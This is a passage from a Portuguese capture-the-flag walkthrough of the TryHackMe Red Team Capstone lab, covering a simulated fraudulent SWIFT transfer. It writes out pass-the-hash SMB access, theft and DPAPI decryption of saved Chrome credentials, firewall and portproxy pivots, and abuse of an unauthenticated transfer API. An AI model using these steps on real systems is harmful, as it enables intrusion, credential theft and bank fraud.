  -X 'netsh advfirewall firewall add rule name="Capstone SWIFT temporary" dir=in action=allow protocol=TCP localport=8080 remoteip=10.200.X.100'

proxychains4 -f /tmp/root-proxy.conf curl -I \
  -H 'Host: swift.bank.thereserve.loc' \
  http://10.200.X.61:8080/
```

Um `HTTP 200` confirma a rota. Nos comandos seguintes, substitua `X` pelo octeto da sua rede e envie sempre o cabeçalho `Host: swift.bank.thereserve.loc`. Guarde `SWIFT_URL=http://10.200.X.61:8080` na Kali para reduzir erros de digitação. Ao encerrar, exclua **a regra e o portproxy que você criou**, com `netsh advfirewall firewall delete rule name="Capstone SWIFT temporary"` e `netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=10.200.X.61` no JMP.

## Tarefa 3, pergunta 17 - Flag-17: Access to SWIFT application

No e-Citizen, abra `Submit proof of compromise` e selecione a prova 17. Anote os dados fornecidos **na sua sessão**: Source/Destination Email, Password e AccountID. O valor indicado é `10.000.000`. Faça login na aplicação com a conta Source; o JSON deve mostrar `Role=user`. O JavaScript usa `POST /api/transfer` com os campos `sender`, `receiver` e `amount`, codificados como formulário. Os dois primeiros campos recebem **AccountID**, não o e-mail. No teste, a API aceitou a transferência sem transportar o token do login:

```bash
export SWIFT_URL='http://10.200.X.61:8080'
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  --data-urlencode 'email=<SOURCE_EMAIL>' \
  --data-urlencode 'password=<SOURCE_PASSWORD>' \
  "$SWIFT_URL/api/login"

proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  --data-urlencode 'sender=<SOURCE_ACCOUNT_ID>' \
  --data-urlencode 'receiver=<DESTINATION_ACCOUNT_ID>' \
  --data-urlencode 'amount=10000000' \
  "$SWIFT_URL/api/transfer"
```

A aplicação deve responder `Check your email for the confirmation PIN number!`. Responda `Y` maiúsculo no e-Citizen. O retorno `Well done! Check your email!` indica aceite; a mensagem IMAP contém a flag 17 e o PIN da transferência. Guarde esse PIN e os dados das duas contas para a prova 20. A transação desta etapa ainda não está confirmada nem capturada.

Resposta: `THM{6bc...}`

## Tarefa 3, pergunta 18 - Flag-18: Access to SWIFT application as capturer

O e-Citizen criará **outra** transação de teste quando você abrir a prova 18. Primeiro obtenha uma conta do papel `capturer`. No WORK1 bancário (`.51`), o perfil de `g.watson` contém `C:\Users\g.watson\Documents\SWIFT\swift.txt`. A nota de ativação informa que sua senha recente do Active Directory foi replicada ao SWIFT e mostra o valor. Leia-a com o hash `BANK/Administrator` pela rota do ROOTDC:

```bash
proxychains4 -f /tmp/root-proxy.conf \
  impacket-smbclient -hashes :<NT_HASH_ADMIN_BANK> \
  bank.thereserve.loc/Administrator@10.200.X.51
```

No prompt SMB:

```text
use C$
cd Users
cd g.watson
cd Documents
cd SWIFT
ls
cat swift.txt
```

Antes de selecionar a prova 18, autentique no SWIFT com o e-mail de `g.watson` e a senha da nota, conserve o `Token` do JSON e salve o conjunto atual de transações. O login usa `POST /api/login` com `email,password`, e o token vai no cabeçalho `Authorization: Bearer`. Os caminhos da API abaixo foram validados na aplicação:

```bash
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  --data-urlencode 'email=<EMAIL_CAPTURER>' \
  --data-urlencode 'password=<SENHA_CAPTURER>' \
  "$SWIFT_URL/api/login" | tee /tmp/capstone-capturer-login.json

CAPTURER_TOKEN=$(jq -r '.Token' /tmp/capstone-capturer-login.json)
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  -H "Authorization: Bearer $CAPTURER_TOKEN" \
  "$SWIFT_URL/api/transactions" > /tmp/capstone-before-18.json
```

Confira no JSON de login que `Role` é `capturer`. Agora abra a prova 18 no e-Citizen e anote os IDs FROM e TO exibidos. Busque a lista novamente e identifique **somente o ID novo**. Confirme que o item novo tem FROM e TO informados pelo portal, `Amount=1`, `IsConfirmed=true`, `IsCaptured=false` e `IsApproved=false`. Isso evita capturar a transferência real da prova 17 ou um ensaio anterior:

```bash
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  -H "Authorization: Bearer $CAPTURER_TOKEN" \
  "$SWIFT_URL/api/transactions" > /tmp/capstone-after-18.json

jq -r '.[].ID' /tmp/capstone-before-18.json | sort > /tmp/capstone-ids-before-18
jq -r '.[].ID' /tmp/capstone-after-18.json | sort > /tmp/capstone-ids-after-18
comm -13 /tmp/capstone-ids-before-18 /tmp/capstone-ids-after-18
jq --arg id '<ID_NOVO>' '.[] | select((.ID | tostring) == $id)' /tmp/capstone-after-18.json
```

Somente depois dessa conferência, capture a dummy pelo mesmo endpoint. A aplicação espera `isApproved=true` mesmo para o papel capturer; o estado resultante dessa ação é `IsCaptured=true`, enquanto `IsApproved` continua `false`:

```bash
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  -H "Authorization: Bearer $CAPTURER_TOKEN" \
  --data-urlencode 'id=<ID_NOVO_DA_PROVA_18>' \
  --data-urlencode 'isApproved=true' \
  "$SWIFT_URL/api/transactions"
```

Confirme o estado com outro `GET /api/transactions`. Responda `Y` no e-Citizen e leia a flag 18 no IMAP. Os IDs e tokens são particulares de cada instância; não reutilize os valores de outro laboratório.

Resposta: `THM{204...}`

## Tarefa 3, pergunta 19 - Flag-19: Access to SWIFT application as approver

Use uma conta do papel `approver`. No JMP (`.61`), a nota `C:\Users\a.holt\Documents\Swift\swift.txt` confirma que a senha SWIFT de `a.holt` é **única e não replica a senha do AD**. A entrada salva do Chrome fica em `C:\Users\a.holt\AppData\Local\Google\Chrome\User Data\Default\Login Data`: a tabela SQLite `logins` contém a URL `http://swift.bank.thereserve.loc/login` e o usuário `a.holt@bank.thereserve.loc`. O valor da senha está cifrado. A sequência abaixo foi reproduzida com os artefatos desta instância, sem precisar alterar a senha da conta.

Crie uma pasta temporária na Kali e copie pelo SMB do JMP o banco `Login Data`, o arquivo `Local State` e a masterkey do perfil `a.holt`. O diretório `Protect` mostra o SID do usuário; dentro dele, identifique o arquivo cujo nome é um GUID (na execução testada, havia somente um além de `BK-BANK` e `Preferred`):

```bash
mkdir -p /tmp/capstone-dpapi
proxychains4 -f /tmp/root-proxy.conf \
  impacket-smbclient -hashes :<NT_HASH_ADMIN_BANK> \
  bank.thereserve.loc/Administrator@10.200.X.61
```

No prompt SMB:

```text
use C$
lcd /tmp/capstone-dpapi
cd \Users\a.holt\AppData\Local\Google\Chrome\User Data
get Local State
cd Default
get Login Data
cd \Users\a.holt\AppData\Roaming\Microsoft\Protect
ls
cd <SID_DE_A.HOLT>
ls
get <ARQUIVO_GUID_DA_MASTERKEY>
```

Como `BANK/Administrator`, exporte a chave de recuperação DPAPI do domínio no BANKDC (`.101`). Execute no diretório temporário para manter os artefatos juntos; o Impacket cria um arquivo `G$BCKUPKEY_<GUID>.pvk`. Use esse PVK para abrir a masterkey do perfil:

```bash
cd /tmp/capstone-dpapi
proxychains4 -f /tmp/root-proxy.conf \
  impacket-dpapi backupkeys \
  -t bank.thereserve.loc/Administrator@10.200.X.101 \
  -hashes :<NT_HASH_ADMIN_BANK> --export

PVK_FILE=$(find /tmp/capstone-dpapi -maxdepth 1 \
  -name 'G$BCKUPKEY_*.pvk' -print -quit)
test -n "$PVK_FILE"
impacket-dpapi masterkey \
  -file '/tmp/capstone-dpapi/<ARQUIVO_GUID_DA_MASTERKEY>' \
  -pvk "$PVK_FILE" | tee /tmp/capstone-dpapi/masterkey.log

MASTERKEY_HEX=$(grep -oE 'Decrypted key: 0x[[:xdigit:]]+' \
  /tmp/capstone-dpapi/masterkey.log | tail -1 | awk '{print $3}')
test -n "$MASTERKEY_HEX"
```

O script auxiliar abre `Local State.os_crypt.encrypted_key` com essa masterkey, usa a chave AES resultante para decifrar o `password_value` da entrada SWIFT no SQLite e verifica a tag AES-GCM. Execute-o na pasta desta categoria do repositório, com seus arquivos locais; a senha aparece somente no terminal da Kali:

```bash
GUIDE_DIR='<CAMINHO_DO_REPOSITORIO>/categorias/exploracao-web-e-sistemas'
python3 "$GUIDE_DIR/scripts/capstone_chrome_swift.py" \
  --local-state '/tmp/capstone-dpapi/Local State' \
  --login-data '/tmp/capstone-dpapi/Login Data' \
  --masterkey-hex "$MASTERKEY_HEX"
```

No teste com os arquivos do JMP, a senha produzida coincidiu exatamente com a credencial `approver` aceita pelo SWIFT. Use **a senha recuperada na sua instância** no login abaixo. O e-Citizen exige que a aprovação venha **do JMP**. O encaminhamento criado na etapa 14 cumpre essa exigência: a conexão da Kali chega ao SWIFT por esse host. Faça o login, confirme `Role=approver` e salve um baseline de `GET /api/approver` **antes** de abrir a prova 19:

```bash
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  --data-urlencode 'email=<EMAIL_APPROVER>' \
  --data-urlencode 'password=<SENHA_APPROVER>' \
  "$SWIFT_URL/api/login" | tee /tmp/capstone-approver-login.json

APPROVER_TOKEN=$(jq -r '.Token' /tmp/capstone-approver-login.json)
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  -H "Authorization: Bearer $APPROVER_TOKEN" \
  "$SWIFT_URL/api/approver" > /tmp/capstone-before-19.json
```

Abra então a prova 19 no e-Citizen e anote os IDs FROM/TO que ela mostrar. A nova lista deve ter um ID que não estava no baseline. Confira os IDs das contas, `Amount=1`, `IsConfirmed=true`, `IsCaptured=true` e `IsApproved=false` antes de agir:

```bash
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  -H "Authorization: Bearer $APPROVER_TOKEN" \
  "$SWIFT_URL/api/approver" > /tmp/capstone-after-19.json

jq -r '.[].ID' /tmp/capstone-before-19.json | sort > /tmp/capstone-ids-before-19
jq -r '.[].ID' /tmp/capstone-after-19.json | sort > /tmp/capstone-ids-after-19
comm -13 /tmp/capstone-ids-before-19 /tmp/capstone-ids-after-19
jq --arg id '<ID_NOVO>' '.[] | select((.ID | tostring) == $id)' /tmp/capstone-after-19.json
```

Aprove somente o ID novo da prova 19. O formulário usa os mesmos nomes de campos da etapa capturer, mas o endpoint é `/api/approver`:

```bash
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  -H "Authorization: Bearer $APPROVER_TOKEN" \
  --data-urlencode 'id=<ID_NOVO_DA_PROVA_19>' \
  --data-urlencode 'isApproved=true' \
  "$SWIFT_URL/api/approver"
```

Confira `IsApproved=true` e `Status=true` no `GET /api/approver`. Após `Y` no e-Citizen, leia a flag 19.

Resposta: `THM{e53...}`

## Tarefa 3, pergunta 20 - Flag-20: Simulated fraudulent transfer made

Esta prova retoma a transação de **10.000.000** criada na prova 17, não as duas dummies das provas 18 e 19. Entre no SWIFT com o e-mail e a senha da conta **Destination** fornecidos pelo e-Citizen na prova 17. Use o PIN enviado no mesmo e-mail da flag 17 para confirmar a transferência. Há uma sutileza importante no formulário `/api/confirm`: `email` é o **Source Email**, enquanto `id` é o **Receiver AccountID**, isto é, o ID da conta Destination. O ID da transação original será usado mais tarde para capturar e aprovar. Trocar essas identidades causou erro HTTP 400 no laboratório.

```bash
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  --data-urlencode 'email=<DESTINATION_EMAIL>' \
  --data-urlencode 'password=<DESTINATION_PASSWORD>' \
  "$SWIFT_URL/api/login"

proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  --data-urlencode 'email=<SOURCE_EMAIL>' \
  --data-urlencode 'id=<DESTINATION_ACCOUNT_ID>' \
  --data-urlencode 'pin=<PIN_DO_EMAIL_DA_PROVA_17>' \
  --data-urlencode 'comments=' \
  "$SWIFT_URL/api/confirm"
```

O POST de confirmação retornou `Confirmed! Admin confirms and forwards transactions every 2 minutes!` na execução testada. Ele não precisou de Bearer token, embora o login Destination faça parte da instrução do e-Citizen. Agora consulte `/api/transactions` com o token capturer da etapa 16 e localize **a transação original** pelos AccountIDs Source/Destination e `Amount=10000000`. Ela deve estar `IsConfirmed=true`, `IsCaptured=false` e `IsApproved=false`. Não use os IDs de transação das provas 18 e 19:

```bash
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  -H "Authorization: Bearer $CAPTURER_TOKEN" \
  "$SWIFT_URL/api/transactions" > /tmp/capstone-original.json

jq --arg src '<SOURCE_ACCOUNT_ID>' --arg dst '<DESTINATION_ACCOUNT_ID>' \
  '.[] | select((.From | tostring) == $src and (.To | tostring) == $dst and (.Amount | tonumber) == 10000000)' \
  /tmp/capstone-original.json
```

Depois de conferir o registro, capture seu `ID` com o token capturer, confirme `IsCaptured=true` por GET e aprove **o mesmo ID** com o token approver da etapa 17. A aprovação deve passar pelo JMP, como nas etapas anteriores:

```bash
export ORIGINAL_TRANSACTION_ID='<ID_DA_TRANSFERENCIA_DE_10000000>'
proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  -H "Authorization: Bearer $CAPTURER_TOKEN" \
  --data-urlencode "id=$ORIGINAL_TRANSACTION_ID" \
  --data-urlencode 'isApproved=true' \
  "$SWIFT_URL/api/transactions"

proxychains4 -f /tmp/root-proxy.conf curl -sS \
  -H 'Host: swift.bank.thereserve.loc' \
  -H "Authorization: Bearer $APPROVER_TOKEN" \
  --data-urlencode "id=$ORIGINAL_TRANSACTION_ID" \
  --data-urlencode 'isApproved=true' \
  "$SWIFT_URL/api/approver"
```

Consulte o registro final. Os quatro campos devem ser `Status=true`, `IsConfirmed=true`, `IsCaptured=true` e `IsApproved=true`. Responda `Y` no e-Citizen; `Well done! You made it to the end! Check your email for the final flag!` confirma o encerramento. Leia no IMAP a flag 20. Os e-mails, AccountIDs, IDs de transação, PIN e tokens mudam com o cadastro; obtenha-os na sua própria execução.

Resposta: `THM{fd1...}`

Ao terminar, remova os arquivos com credenciais e chaves temporárias da Kali, a regra e o portproxy criados no JMP e as chaves SSH temporárias dos pivôs. Encerre a rede da sala quando não precisar mais dela.

## Arquivos auxiliares

- [capstone_pivot_key.sh](scripts/capstone_pivot_key.sh) - gera uma chave temporária no servidor VPN e devolve a chave pública à Kali pelo callback HTTP.
- [capstone_pivot_reverse.sh](scripts/capstone_pivot_reverse.sh) - estabelece o SOCKS reverso `1081` a partir desse servidor com a chave temporária.
- [capstone_chrome_swift.py](scripts/capstone_chrome_swift.py) - combina a masterkey DPAPI recuperada, `Local State` e `Login Data` para abrir a credencial SWIFT salva pelo Chrome no laboratório.

Os dois arquivos reproduzem a lógica de `pivot.sh` e `run.sh` da etapa 7, recebendo o IP da Kali como argumento. O guia inclui os scripts completos em linha para permitir a execução sem baixar arquivos adicionais.

## Referência

- [Descrição e regras da própria sala](https://tryhackme.com/room/redteamcapstonechallenge) - escopo, diagrama, registro, provas e fluxo SWIFT.
- [Invoke-Kerberoast do projeto Empire](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/Invoke-Kerberoast.ps1) - ferramenta para solicitar o tíquete no WRK1; revise o script antes de executá-lo.
